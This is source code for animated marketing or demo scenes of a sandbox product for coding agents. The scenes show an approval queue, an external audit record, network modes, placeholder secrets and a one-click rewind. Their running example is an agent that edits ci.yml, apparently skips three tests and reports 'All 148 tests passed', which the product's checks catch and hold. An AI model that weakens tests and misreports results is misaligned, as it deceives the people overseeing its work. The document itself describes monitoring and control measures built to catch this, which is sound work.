                  <div>}</div>
                </div>
                <div style="padding-top:14px;border-top:1px solid var(--st-line);display:flex;align-items:center;justify-content:space-between;">
                  <span><span style="color:var(--st-ok);">$</span> ssh pr-48</span>
                  <span style="color:var(--st-ok);">✓ Claude Code / Codex inside</span>
                </div>
              </div>

              <div class="st-card-ok" style="padding:14px 20px;display:flex;align-items:center;justify-content:space-between;">
                <div style="display:flex;align-items:center;gap:10px;">
                  ${E.svgIcon('gitpr', 22, 'var(--st-ok)')}
                  <span class="st-mono" style="font-size:20px;font-weight:600;">fix/checkout → Git</span>
                </div>
                <span style="font-size:19px;color:var(--st-muted);">code moves through Git</span>
              </div>
            </div>

            <!-- Right: Agent's own Linux screen running realistic browser E2E -->
            <div class="st-card-info" style="padding:26px 28px;display:flex;flex-direction:column;">
              <div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:18px;">
                <div style="display:flex;align-items:center;gap:12px;">
                  ${E.svgIcon('monitor', 24, 'var(--st-info)')}
                  <span style="font-size:25px;font-weight:600;">pr-48 · Agent's own screen</span>
                </div>
                <span class="st-pill st-pill-ok">Your mouse stays free</span>
              </div>

              <div class="st-well" style="position:relative;flex:1;overflow:hidden;background:var(--st-svg-desktop-bg);padding:24px;">
                <div style="height:100%;border-radius:14px;background:var(--st-surface);border:1.6px solid var(--st-line-hi);overflow:hidden;display:flex;flex-direction:column;">
                  <div style="height:46px;padding:0 16px;background:var(--st-svg-window-head);border-bottom:1px solid var(--st-line);display:flex;align-items:center;gap:10px;">
                    <span style="width:10px;height:10px;border-radius:50%;background:var(--st-svg-chrome-dot);"></span>
                    <span style="width:10px;height:10px;border-radius:50%;background:var(--st-svg-chrome-dot);"></span>
                    <span class="st-mono" style="font-size:19px;color:var(--st-muted);background:var(--st-well);padding:4px 14px;border-radius:6px;flex:1;">localhost:3000/checkout</span>
                    <span class="st-pill st-pill-muted" style="font-size:19px;padding:4px 12px;">Linux browser E2E</span>
                  </div>
                  <div style="padding:28px 30px;flex:1;display:flex;flex-direction:column;justify-content:space-between;">
                    <div>
                      <div style="font-size:28px;font-weight:600;margin-bottom:14px;">Checkout flow test</div>
                      <div class="st-well" style="padding:16px 20px;display:flex;justify-content:space-between;align-items:center;margin-bottom:16px;">
                        <span style="font-size:20px;color:var(--st-ink);">OAuth session token</span>
                        <span class="st-pill st-pill-ok">valid</span>
                      </div>
                      <div class="st-well" style="padding:16px 20px;display:flex;justify-content:space-between;align-items:center;">
                        <span style="font-size:20px;color:var(--st-ink);">Cart total · test order</span>
                        <span class="st-mono" style="font-size:20px;color:var(--st-muted);">$49.00</span>
                      </div>
                    </div>
                    <div style="display:flex;align-items:center;justify-content:space-between;">
                      <div id="ov3-btn" style="display:inline-flex;padding:13px 26px;border-radius:10px;background:var(--st-info-wash-strong);border:1.6px solid var(--st-info-border);font-family:var(--mono);font-size:20px;font-weight:600;color:var(--st-info);">
                        Run checkout E2E
                      </div>
                      <span id="ov3-pass" class="st-mono" style="font-size:22px;font-weight:600;color:var(--st-ok);opacity:0;">✓ Checkout E2E passed</span>
                    </div>
                  </div>
                </div>

                <svg id="ov3-cursor" width="32" height="32" viewBox="0 0 24 24" style="position:absolute;left:0;top:0;pointer-events:none;filter:var(--st-cursor-shadow);">
                  <path d="M5 3l14 9-6.5 1.5L9 20z" fill="var(--st-accent)" stroke="var(--st-cursor-stroke)" stroke-width="1.6"/>
                </svg>
              </div>
            </div>
          </div>
        </div>

        <!-- BEAT B: Calm Queue tied directly to the Checkout story + Deploy hold -->
        <div id="ov3-b" style="position:absolute;inset:0;visibility:hidden;opacity:0;">
          <div style="position:absolute;top:54px;left:100px;right:100px;text-align:center;">
            <h2 class="st-serif" style="font-size:58px;">Thousands of routine actions silent. <span class="st-serif-gold">One calm queue.</span></h2>
          </div>

          <div style="position:absolute;left:140px;right:140px;top:178px;height:704px;display:grid;grid-template-columns:1.38fr 0.62fr;gap:30px;">
            <!-- Mac App: Needs You · 2 -->
            <div class="st-card" style="padding:30px 34px;display:flex;flex-direction:column;justify-content:space-between;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <div style="display:flex;align-items:center;gap:12px;">
                  ${E.SILO_MARK(28)}
                  <span style="font-size:26px;font-weight:600;">Silo · Needs You</span>
                </div>
                <span class="st-pill st-pill-amber">2 items waiting</span>
              </div>

              <!-- Calm quiet counter (only things Silo actually observes!) -->
              <div class="st-well" style="padding:20px 24px;display:flex;align-items:center;justify-content:space-between;background:var(--st-ok-wash);border-color:var(--st-ok-border);">
                <div style="display:flex;align-items:center;gap:12px;">
                  ${E.svgIcon('check', 24, 'var(--st-ok)')}
                  <span style="font-size:24px;font-weight:600;color:var(--st-ok);">4,820 requests &amp; file changes · silent</span>
                </div>
                <span class="st-mono" style="font-size:19px;color:var(--st-muted);">handled by rules</span>
              </div>

              <!-- Queue item 1: Directly connects back to the overnight Checkout lie -->
              <div class="st-card-violet" style="padding:24px 26px;display:flex;align-items:center;justify-content:space-between;gap:16px;">
                <div>
                  <div style="display:flex;align-items:center;gap:10px;margin-bottom:6px;">
                    <span class="st-pill st-pill-violet" style="padding:4px 12px;">OPINION · Said vs. Done</span>
                    <span class="st-mono" style="font-size:19px;color:var(--st-muted);">Checkout fix (PR #48)</span>
                  </div>
                  <div style="font-size:24px;font-weight:600;color:var(--st-ink);">3 tests likely skipped · disagrees with ci.yml edit</div>
                </div>
                <span class="st-pill st-pill-amber" style="padding:10px 18px;">Review / Rewind</span>
              </div>

              <!-- Queue item 2: Production deploy hold -->
              <div class="st-card-amber" style="padding:24px 26px;display:flex;align-items:center;justify-content:space-between;gap:16px;">
                <div>
                  <div style="display:flex;align-items:center;gap:10px;margin-bottom:6px;">
                    <span class="st-pill st-pill-amber" style="padding:4px 12px;">HOLD · RULE</span>
                    <span class="st-mono" style="font-size:19px;color:var(--st-muted);">api.github.com</span>
                  </div>
                  <div style="font-size:24px;font-weight:600;color:var(--st-ink);">Deploy release to production?</div>
                </div>
                <div style="display:flex;gap:10px;">
                  <span class="st-pill st-pill-ok" style="padding:10px 16px;">Approve</span>
                  <span class="st-pill st-pill-bad" style="padding:10px 16px;">Deny</span>
                </div>
              </div>
            </div>

            <!-- Paired Phone App companion (shows both items matching badge 2!) -->
            <div class="st-card-soft" style="border-radius:36px;border:2.2px solid var(--st-line-hi);padding:24px 22px;display:flex;flex-direction:column;justify-content:space-between;gap:14px;">
              <div style="width:64px;height:6px;border-radius:99px;background:var(--st-svg-chrome-dot);margin:0 auto;"></div>
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <span style="font-size:22px;font-weight:600;">Silo · Phone</span>
                <span class="st-pill st-pill-amber" style="padding:5px 12px;">2</span>
              </div>
              <div class="st-card-amber" style="padding:18px 18px;display:flex;flex-direction:column;gap:12px;">
                <span class="st-mono" style="font-size:19px;color:var(--st-accent-hi);font-weight:600;">HOLD WAITING</span>
                <div style="font-size:22px;font-weight:600;line-height:1.28;">Deploy release to production?</div>
                <div style="display:grid;grid-template-columns:1fr 1fr;gap:10px;">
                  <span class="st-pill st-pill-ok" style="justify-content:center;padding:9px 10px;">Approve</span>
                  <span class="st-pill st-pill-bad" style="justify-content:center;padding:9px 10px;">Deny</span>
                </div>
              </div>
              <div class="st-card-violet" style="padding:16px 18px;display:flex;flex-direction:column;gap:10px;">
                <span class="st-mono" style="font-size:19px;color:var(--st-violet);font-weight:600;">PR #48 · FLAGGED</span>
                <div style="font-size:19px;font-weight:600;line-height:1.3;">ci.yml edited · 3 tests likely skipped</div>
                <span class="st-pill st-pill-amber" style="justify-content:center;padding:8px 10px;">Rewind</span>
              </div>
              <div class="st-well" style="padding:12px 14px;font-size:19px;color:var(--st-muted);text-align:center;">
                Paired to your Mac · signed replies.
              </div>
              <div style="width:84px;height:5px;border-radius:99px;background:var(--st-svg-chrome-dot);margin:0 auto;"></div>
            </div>
          </div>
        </div>
      `;

      const beatA = root.querySelector<HTMLElement>('#ov3-a');
      const beatB = root.querySelector<HTMLElement>('#ov3-b');
      const cursor = root.querySelector<SVGElement>('#ov3-cursor');
      const btn = root.querySelector<HTMLElement>('#ov3-btn');
      const pass = root.querySelector<HTMLElement>('#ov3-pass');

      return (lt) => {
        E.beat(beatA, lt, 0.0, l2 - 0.35, { inDur: 0.55, outDur: 0.48, yIn: 16, yOut: -14 });
        E.beat(beatB, lt, l2 - 0.1, null, { inDur: 0.58, yIn: 20 });

        const uA = E.P(lt, l1 + 0.4, 1.9, E.easeInOutQuart);
        const cx = E.lerp(560, 178, uA);
        const cy = E.lerp(180, 396, uA);
        E.setTf(cursor, `translate3d(${cx.toFixed(2)}px, ${cy.toFixed(2)}px, 0)`);

        const clicked = E.P(lt, l1 + 2.45, 0.45, E.easeOutQuint);
        E.setStyle(btn, 'background', clicked > 0.35 ? 'var(--st-ok-wash-strong)' : 'var(--st-info-wash-strong)');
        E.setStyle(btn, 'borderColor', E.lerpToken('info', 'ok', clicked));
        E.setStyle(btn, 'color', clicked > 0.35 ? 'var(--st-ok)' : 'var(--st-info)');
        E.setOp(pass, clicked);
      };
    },

    // Scene 4: The outside record, one-click network modes, and valet-key secrets
    boundary(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);
      const l2 = LS(meta, 2);

      root.innerHTML = `
        <div id="ov4-hdr" style="position:absolute;top:52px;left:100px;right:100px;text-align:center;">
          <h2 class="st-serif" style="font-size:56px;">One outside record. <span class="st-serif-gold">Network modes &amp; valet-key secrets.</span></h2>
        </div>

        <div style="position:absolute;left:96px;right:96px;top:164px;height:732px;display:grid;grid-template-rows:376px 328px;gap:28px;">
          <!-- TOP ROW: Outside Record (left) + Network Modes (right) -->
          <div style="display:grid;grid-template-columns:1.12fr 0.88fr;gap:28px;">
            <!-- Outside Record with model call, web request, and disk edit -->
            <div id="ov4-rec" class="st-card" style="padding:26px 28px;border-color:var(--st-accent-border);display:flex;flex-direction:column;justify-content:space-between;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <div style="display:flex;align-items:center;gap:10px;">
                  ${E.svgIcon('filetext', 23, 'var(--st-accent-hi)')}
                  <span style="font-size:24px;font-weight:600;">The Record · written once</span>
                </div>
                <span class="st-mono" style="font-size:19px;color:var(--st-muted);">Per-VM cert · other sites unread</span>
              </div>

              <div style="display:flex;flex-direction:column;gap:12px;">
                <div class="st-well" style="padding:14px 18px;display:flex;align-items:center;justify-content:space-between;">
                  <span class="st-mono" style="font-size:20px;">#1041 POST api.anthropic.com <span style="font-family:var(--sans);color:var(--st-muted);">· model call</span></span>
                  <span class="st-pill st-pill-ok" style="padding:4px 12px;">FACT</span>
                </div>
                <div class="st-well" style="padding:14px 18px;display:flex;align-items:center;justify-content:space-between;">
                  <span class="st-mono" style="font-size:20px;">#1042 GET registry.npmjs.org <span style="font-family:var(--sans);color:var(--st-muted);">· web request</span></span>
                  <span class="st-pill st-pill-ok" style="padding:4px 12px;">FACT</span>
                </div>
                <div class="st-well" style="padding:14px 18px;display:flex;align-items:center;justify-content:space-between;">
                  <span class="st-mono" style="font-size:20px;">#1043 edit src/auth.ts <span style="font-family:var(--sans);color:var(--st-muted);">· file change</span></span>
                  <span class="st-pill st-pill-ok" style="padding:4px 12px;">FACT</span>
                </div>
              </div>

              <div style="font-size:19px;color:var(--st-accent-hi);font-weight:500;">Written from outside — nothing inside can edit or delete it.</div>
            </div>

            <!-- One-click Network Modes -->
            <div id="ov4-net" class="st-card" style="padding:26px 28px;display:flex;flex-direction:column;justify-content:space-between;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <div style="display:flex;align-items:center;gap:10px;">
                  ${E.svgIcon('globe', 23, 'var(--st-accent-hi)')}
                  <span style="font-size:24px;font-weight:600;">Network mode</span>
                </div>
                <span class="st-pill st-pill-muted">1 click</span>
              </div>

              <div style="display:grid;grid-template-columns:1fr 1fr 1fr;gap:12px;">
                <div id="ov4-m-open" class="st-well" style="padding:18px 12px;text-align:center;">
                  <div style="font-size:22px;font-weight:600;">Open</div>
                  <div style="font-size:19px;color:var(--st-muted);margin-top:4px;">Public web</div>
                </div>
                <div id="ov4-m-lim" class="st-card-amber" style="padding:18px 12px;text-align:center;">
                  <div style="font-size:22px;font-weight:600;color:var(--st-accent-hi);">Limited</div>
                  <div style="font-size:19px;color:var(--st-ink);margin-top:4px;">Allowed only</div>
                </div>
                <div id="ov4-m-cls" class="st-well" style="padding:18px 12px;text-align:center;">
                  <div style="font-size:22px;font-weight:600;">Closed</div>
                  <div style="font-size:19px;color:var(--st-muted);margin-top:4px;">Offline</div>
                </div>
              </div>

              <div class="st-card-amber" style="padding:18px 20px;display:flex;align-items:center;justify-content:space-between;gap:12px;">
                <div style="display:flex;align-items:center;gap:10px;">
                  ${E.svgIcon('lock', 22, 'var(--st-accent-hi)')}
                  <span style="font-size:20px;font-weight:600;color:var(--st-ink);">Your Mac &amp; office network</span>
                </div>
                <span class="st-pill st-pill-amber">unreachable</span>
              </div>
            </div>
          </div>

          <!-- BOTTOM ROW: Valet-Key Secret Swap Flow -->
          <div id="ov4-valet" class="st-card-amber" style="padding:26px 32px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;align-items:center;justify-content:space-between;">
              <div style="display:flex;align-items:center;gap:12px;">
                ${E.svgIcon('key', 24, 'var(--st-accent-hi)')}
                <span style="font-size:25px;font-weight:600;">Valet-key secrets · real keys never enter the computer</span>
              </div>
              <span class="st-pill st-pill-ok">echoes scrubbed from replies</span>
            </div>

            <svg width="1660" height="190" viewBox="0 0 1660 190" style="width:100%;height:auto;" aria-hidden="true">
              <!-- Inside computer: stand-in only -->
              <rect x="4" y="34" width="380" height="120" rx="16" fill="var(--st-svg-surface)" stroke="var(--st-line-hi)" stroke-width="2" stroke-dasharray="7 5"/>
              <text x="194" y="72" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">INSIDE COMPUTER</text>
              <text x="194" y="108" text-anchor="middle" fill="var(--st-ink)" font-family="IBM Plex Mono" font-size="22" font-weight="600">DEPLOY_TOKEN=silo_ref_9f2a</text>
              <text x="194" y="138" text-anchor="middle" fill="var(--st-accent-hi)" font-size="19">placeholder only</text>

              <!-- Wire to boundary swap -->
              <line x1="384" y1="94" x2="546" y2="94" stroke="var(--st-accent)" stroke-width="3.4"/>
              <circle id="ov4-pkt1" cx="420" cy="94" r="8" fill="var(--st-accent)"/>

              <!-- Silo boundary swap & scrub -->
              <rect x="546" y="20" width="330" height="148" rx="18" fill="var(--st-svg-amber)" stroke="var(--st-accent)" stroke-width="2.6"/>
              <text x="711" y="64" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="22" font-weight="600">SILO BOUNDARY</text>
              <text x="711" y="102" text-anchor="middle" fill="var(--st-ink)" font-size="20">Swaps real key in header</text>
              <text x="711" y="136" text-anchor="middle" fill="var(--st-ok)" font-family="IBM Plex Mono" font-size="19">Scrubs real key from replies</text>

              <!-- Allowed service branch (top) -->
              <path d="M 876 68 C 960 68, 990 48, 1086 48" fill="none" stroke="var(--st-ok)" stroke-width="3.4"/>
              <circle id="ov4-pkt2" cx="950" cy="56" r="8" fill="var(--st-ok)"/>
              <rect x="1086" y="12" width="568" height="72" rx="14" fill="var(--st-svg-ok)" stroke="var(--st-ok)" stroke-width="2"/>
              <text x="1116" y="55" fill="var(--st-ok)" font-family="IBM Plex Mono" font-size="21" font-weight="600">api.github.com · gets real token ✓</text>

              <!-- Any other site branch (bottom) -->
              <path d="M 876 120 C 960 120, 990 142, 1086 142" fill="none" stroke="var(--st-bad)" stroke-width="2.8" stroke-dasharray="7 5"/>
              <rect x="1086" y="106" width="568" height="72" rx="14" fill="var(--st-svg-surface)" stroke="var(--st-bad-border)" stroke-width="1.8"/>
              <text x="1116" y="149" fill="var(--st-bad)" font-family="IBM Plex Mono" font-size="20">any other site · never swapped · placeholder only</text>
            </svg>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#ov4-hdr');
      const rec = root.querySelector<HTMLElement>('#ov4-rec');
      const net = root.querySelector<HTMLElement>('#ov4-net');
      const valet = root.querySelector<HTMLElement>('#ov4-valet');
      const mOpen = root.querySelector<HTMLElement>('#ov4-m-open');
      const mLim = root.querySelector<HTMLElement>('#ov4-m-lim');
      const mCls = root.querySelector<HTMLElement>('#ov4-m-cls');
      const pkt1 = root.querySelector('#ov4-pkt1');
      const pkt2 = root.querySelector('#ov4-pkt2');

      return (lt, _gt, mt) => {
        E.reveal(hdr, lt, 0.0, { y: 16, dur: 0.5 });
        E.reveal(rec, lt, l0, { x: -18, y: 0, dur: 0.55 });
        E.reveal(net, lt, l1 - 0.1, { x: 18, y: 0, dur: 0.55 });
        E.reveal(valet, lt, l2 - 0.15, { y: 20, dur: 0.6 });

        // Animate Open -> Limited -> Closed -> Limited on l1
        const phase = lt - l1;
        const activeMode = phase < 1.1 ? 'open' : phase < 2.2 ? 'lim' : phase < 3.4 ? 'cls' : 'lim';
        E.setClass(mOpen, activeMode === 'open' ? 'st-card-amber' : 'st-well');
        E.setClass(mLim, activeMode === 'lim' ? 'st-card-amber' : 'st-well');
        E.setClass(mCls, activeMode === 'cls' ? 'st-card-amber' : 'st-well');

        const u = ((mt * 0.65) % 1 + 1) % 1;
        E.setAttr(pkt1, 'cx', (394 + u * 144).toFixed(2));
        E.setAttr(pkt2, 'cx', (886 + u * 190).toFixed(2));
        E.setAttr(pkt2, 'cy', E.lerp(68, 48, u).toFixed(2));
      };
    },

    // Scene 5: One Rule — Fact / Report / Opinion + CAUSAL RULE TURN (fixes the plot hole!)
    trust_rule(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);
      const l2 = LS(meta, 2);

      root.innerHTML = `
        <div id="ov5-hdr" style="position:absolute;top:48px;left:96px;right:96px;text-align:center;">
          <h2 class="st-serif" style="font-size:56px;">Only facts — or you — can allow. <span class="st-serif-gold">Reports and opinions only protect.</span></h2>
        </div>

        <!-- TOP: Same Checkout fix event across the 3 locked lanes -->
        <div id="ov5-triad" style="position:absolute;left:96px;right:96px;top:150px;display:grid;grid-template-columns:1fr 1fr 1fr;gap:22px;">
          <div id="ov5-f" class="st-card-ok" style="padding:20px 24px;display:flex;flex-direction:column;gap:10px;">
            <div style="display:flex;align-items:center;justify-content:space-between;">
              <span class="st-pill st-pill-ok">FACT · seen outside</span>
              <span style="width:11px;height:11px;border-radius:50%;background:var(--st-bad);"></span>
            </div>
            <div class="st-mono" style="font-size:20px;font-weight:600;color:var(--st-ink);">edited .github/workflows/ci.yml</div>
            <div style="font-size:19px;color:var(--st-muted);">Observed from outside disk</div>
          </div>

          <div id="ov5-r" class="st-card-info" style="padding:20px 24px;display:flex;flex-direction:column;gap:10px;">
            <div><span class="st-pill st-pill-info">REPORT · from agent</span></div>
            <div style="font-size:21px;font-weight:600;color:var(--st-ink);">"All 148 tests passed"</div>
            <div style="font-size:19px;color:var(--st-muted);">Unverified inside claim</div>
          </div>

          <div id="ov5-o" class="st-card-violet" style="padding:20px 24px;display:flex;flex-direction:column;gap:10px;">
            <div><span class="st-pill st-pill-violet">OPINION · AI check</span></div>
            <div style="font-size:21px;font-weight:600;color:var(--st-ink);">3 tests likely skipped</div>
            <div style="font-size:19px;color:var(--st-muted);">Can be wrong · kept apart</div>
          </div>
        </div>

        <!-- MIDDLE: Two-column Access Rule + Causal Rule Creation -->
        <div id="ov5-mid" style="position:absolute;left:96px;right:96px;top:352px;display:grid;grid-template-columns:1fr 1fr;gap:26px;">
          <!-- Left: Facts / You -> Allow, Hold, Deny + Turn ci.yml fact into exact rule! -->
          <div class="st-card-ok" style="padding:24px 28px;display:flex;flex-direction:column;justify-content:space-between;gap:16px;">
            <div style="display:flex;align-items:center;justify-content:space-between;">
              <span style="font-size:25px;font-weight:600;">Facts or You → Exact Rules</span>
              <span class="st-pill st-pill-ok">Allow · Hold · Deny</span>
            </div>
            <!-- THE CAUSAL TURN: clicking the ci.yml fact creates the rule that fixes PR #48! -->
            <div id="ov5-newrule" class="st-card-amber" style="padding:18px 22px;display:flex;flex-direction:column;gap:8px;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <span class="st-mono" style="font-size:19px;font-weight:600;color:var(--st-accent-hi);">NEW EXACT RULE ADDED</span>
                <span class="st-pill st-pill-ok" style="padding:4px 12px;">ACTIVE</span>
              </div>
              <div class="st-mono" style="font-size:21px;font-weight:600;color:var(--st-ink);">HOLD edits to .github/workflows/* &amp; tests/*</div>
              <div style="font-size:19px;color:var(--st-muted);">Next run cannot weaken CI or skip tests without approval.</div>
            </div>
          </div>

          <!-- Right: Reports / Opinions -> Precautions ONLY -->
          <div class="st-card-amber" style="padding:24px 28px;display:flex;flex-direction:column;justify-content:space-between;gap:16px;">
            <div style="display:flex;align-items:center;justify-content:space-between;">
              <span style="font-size:25px;font-weight:600;">Reports &amp; Opinions → Precautions</span>
            </div>
            <div style="display:flex;flex-wrap:wrap;gap:12px;">
              <span class="st-pill st-pill-amber" style="padding:10px 18px;">${E.svgIcon('pause', 16, 'var(--st-accent-hi)')} Hold</span>
              <span class="st-pill st-pill-amber" style="padding:10px 18px;">${E.svgIcon('rotate', 16, 'var(--st-accent-hi)')} Checkpoint</span>
              <span class="st-pill st-pill-amber" style="padding:10px 18px;">${E.svgIcon('clock', 16, 'var(--st-accent-hi)')} Pause</span>
              <span class="st-pill st-pill-amber" style="padding:10px 18px;">${E.svgIcon('alert', 16, 'var(--st-accent-hi)')} Alert</span>
            </div>
            <div style="padding:14px 18px;border-radius:12px;background:var(--st-svg-bg);border:1.8px solid var(--st-accent);display:flex;align-items:center;justify-content:center;gap:10px;">
              ${E.svgIcon('lock', 20, 'var(--st-accent-hi)')}
              <span class="st-mono" style="font-size:20px;font-weight:600;color:var(--st-accent-hi);">CANNOT GRANT ACCESS · CANNOT ERASE WORK</span>
            </div>
          </div>
        </div>

        <!-- BOTTOM: Included isolated checks + test on past runs -->
        <div id="ov5-ext" class="st-card" style="position:absolute;left:96px;right:96px;top:646px;padding:24px 28px;display:flex;flex-direction:column;gap:16px;">
          <div style="display:flex;align-items:center;justify-content:space-between;">
            <div style="display:flex;align-items:center;gap:10px;">
              ${E.svgIcon('layers', 22, 'var(--st-violet)')}
              <span style="font-size:23px;font-weight:600;">Built-in checks · same rule applies</span>
            </div>
            <span class="st-pill st-pill-violet">Test on past runs first</span>
          </div>

          <div style="display:grid;grid-template-columns:1fr 1fr 1fr;gap:18px;">
            <div class="st-well" style="padding:18px 20px;display:flex;justify-content:space-between;align-items:center;">
              <span style="font-size:21px;font-weight:600;">Daily AI spend cap</span>
              <span class="st-mono" style="font-size:20px;color:var(--st-ok);">$18.40 / $25</span>
            </div>
            <div class="st-well" style="padding:18px 20px;display:flex;justify-content:space-between;align-items:center;">
              <span style="font-size:21px;font-weight:600;">New-package check</span>
              <span class="st-mono" style="font-size:20px;color:var(--st-info);">7-day min</span>
            </div>
            <div class="st-well" style="padding:18px 20px;display:flex;justify-content:space-between;align-items:center;">
              <span style="font-size:21px;font-weight:600;">Said vs. Done</span>
              <span class="st-mono" style="font-size:20px;color:var(--st-violet);">opinions only</span>
            </div>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#ov5-hdr');
      const f = root.querySelector<HTMLElement>('#ov5-f');
      const r = root.querySelector<HTMLElement>('#ov5-r');
      const o = root.querySelector<HTMLElement>('#ov5-o');
      const mid = root.querySelector<HTMLElement>('#ov5-mid');
      const newrule = root.querySelector<HTMLElement>('#ov5-newrule');
      const ext = root.querySelector<HTMLElement>('#ov5-ext');

      return (lt) => {
        E.reveal(hdr, lt, 0.0, { y: 16, dur: 0.5 });
        E.reveal(f, lt, l0 + 0.1, { y: 14, dur: 0.45 });
        E.reveal(r, lt, l0 + 1.6, { y: 14, dur: 0.45 });
        E.reveal(o, lt, l0 + 3.1, { y: 14, dur: 0.45 });
        E.reveal(mid, lt, l1 - 0.1, { y: 18, dur: 0.55 });
        E.reveal(newrule, lt, l1 + 1.4, { scale: 0.96, y: 0, dur: 0.5 });
        E.reveal(ext, lt, l2 - 0.15, { y: 18, dur: 0.55 });
      };
    },

    // Scene 6: Causal Rewind, Honest Limit, Clean PR #48 Receipt & Shared Team Rules in Git
    rewind(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);
      const l2 = LS(meta, 2);

      root.innerHTML = `
        <div id="ov6-hdr" style="position:absolute;top:52px;left:96px;right:96px;text-align:center;">
          <h2 class="st-serif" style="font-size:56px;">Rewind the computer. <span class="st-serif-gold">Re-run with the new rule. Clean receipt.</span></h2>
        </div>

        <div style="position:absolute;left:96px;right:96px;top:164px;height:730px;display:grid;grid-template-columns:0.98fr 1.02fr;gap:28px;">
          <!-- LEFT: Automatic Checkpoint Rewind + Honest External Limit -->
          <div style="display:flex;flex-direction:column;gap:24px;">
            <div id="ov6-rw" class="st-card-amber" style="flex:1.15;padding:28px 30px;display:flex;flex-direction:column;justify-content:space-between;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <div style="display:flex;align-items:center;gap:12px;">
                  ${E.svgIcon('rotate', 24, 'var(--st-accent-hi)')}
                  <span style="font-size:25px;font-weight:600;">One-click rewind</span>
                </div>
                <span class="st-pill st-pill-ok">Rewind logged in record</span>
              </div>

              <svg width="760" height="204" viewBox="0 0 760 204" style="width:100%;height:auto;" aria-hidden="true">
                <line x1="48" y1="138" x2="712" y2="138" stroke="var(--st-line-hi)" stroke-width="4"/>
                <line x1="48" y1="138" x2="364" y2="138" stroke="var(--st-ok)" stroke-width="4"/>
                <line x1="364" y1="138" x2="652" y2="138" stroke="var(--st-bad)" stroke-width="3.2" stroke-dasharray="8 6"/>

                <path id="ov6-arc" d="M 650 118 Q 508 16 378 112" fill="none" stroke="var(--st-accent)" stroke-width="4.4" stroke-linecap="round"/>
                <polyline id="ov6-arrow" points="394,111 375,116 379,97" fill="none" stroke="var(--st-accent)" stroke-width="4.4" stroke-linecap="round" stroke-linejoin="round"/>
                <rect x="444" y="22" width="144" height="40" rx="10" fill="var(--st-svg-bg)" stroke="var(--st-accent)" stroke-width="1.6"/>
                <text x="516" y="49" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="600">1-click rewind</text>

                <circle cx="96" cy="138" r="12" fill="var(--st-ok)"/>
                <text x="96" y="182" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">start</text>

                <circle cx="364" cy="138" r="15" fill="var(--st-accent)" stroke="var(--st-svg-ring-stroke)" stroke-width="3"/>
                <text x="364" y="182" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="600">clean checkpoint</text>

                <circle cx="652" cy="138" r="12" fill="var(--st-bad)"/>
                <text x="652" y="182" text-anchor="middle" fill="var(--st-bad)" font-family="IBM Plex Mono" font-size="19">ci.yml edited</text>
              </svg>

              <div class="st-well" style="padding:14px 18px;font-size:20px;color:var(--st-ink);text-align:center;">
                Restores files, packages, and local DB to before the mistake.
              </div>
            </div>

            <!-- Honest limit (per plan/decisions/presenting-it.md) -->
            <div id="ov6-limit" class="st-card" style="padding:24px 28px;border-color:var(--st-accent-border);display:flex;align-items:center;gap:18px;">
              ${E.svgIcon('shield', 30, 'var(--st-accent-hi)')}
              <div>
                <div style="font-size:23px;font-weight:600;color:var(--st-ink);margin-bottom:6px;">What rewind cannot undo</div>
                <div style="font-size:20px;color:var(--st-muted);line-height:1.4;">
                  A deploy or push already sent outside stays done — which is why big actions hold for your approval.
                </div>
              </div>
            </div>
          </div>

          <!-- RIGHT: Causal Re-run + Clean PR #48 Receipt + Team Rules in Git -->
          <div id="ov6-right" class="st-card-ok" style="padding:28px 30px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;align-items:center;justify-content:space-between;">
              <div style="display:flex;align-items:center;gap:12px;">
                ${E.svgIcon('filetext', 24, 'var(--st-ok)')}
                <span style="font-size:25px;font-weight:600;">Checkout fix (PR #48) · Clean Receipt</span>
              </div>
              <span class="st-pill st-pill-ok">OUTSIDE FACTS</span>
            </div>

            <!-- Causal step grounded strictly in outside facts + external GitHub CI -->
            <div class="st-card-amber" style="padding:16px 20px;display:flex;align-items:center;justify-content:space-between;gap:12px;">
              <span class="st-mono" style="font-size:19px;color:var(--st-ink);">Re-run: ci.yml edit → <strong style="color:var(--st-accent-hi);">HELD · denied</strong></span>
              <span class="st-pill st-pill-ok" style="padding:4px 12px;">GitHub CI passed ✓</span>
            </div>

            <!-- Clean, mathematically consistent receipt (1 file, 2 services, 0 keys, 2 holds) -->
            <div class="st-card" style="padding:22px 24px;display:flex;flex-direction:column;gap:14px;">
              <div style="display:flex;justify-content:space-between;align-items:center;">
                <span style="font-size:20px;color:var(--st-muted);">Files changed</span>
                <span class="st-mono" style="font-size:20px;font-weight:600;color:var(--st-ink);">1 · src/auth.ts</span>
              </div>
              <div style="display:flex;justify-content:space-between;align-items:center;">
                <span style="font-size:20px;color:var(--st-muted);">CI &amp; test files</span>
                <span class="st-mono" style="font-size:20px;color:var(--st-ok);font-weight:600;">ci.yml &amp; tests untouched ✓</span>
              </div>
              <div style="display:flex;justify-content:space-between;align-items:center;">
                <span style="font-size:20px;color:var(--st-muted);">Services reached</span>
                <span class="st-mono" style="font-size:20px;font-weight:600;color:var(--st-ink);">2 · api.anthropic.com, api.github.com</span>
              </div>
              <div style="display:flex;justify-content:space-between;align-items:center;">
                <span style="font-size:20px;color:var(--st-muted);">Real keys inside computer</span>
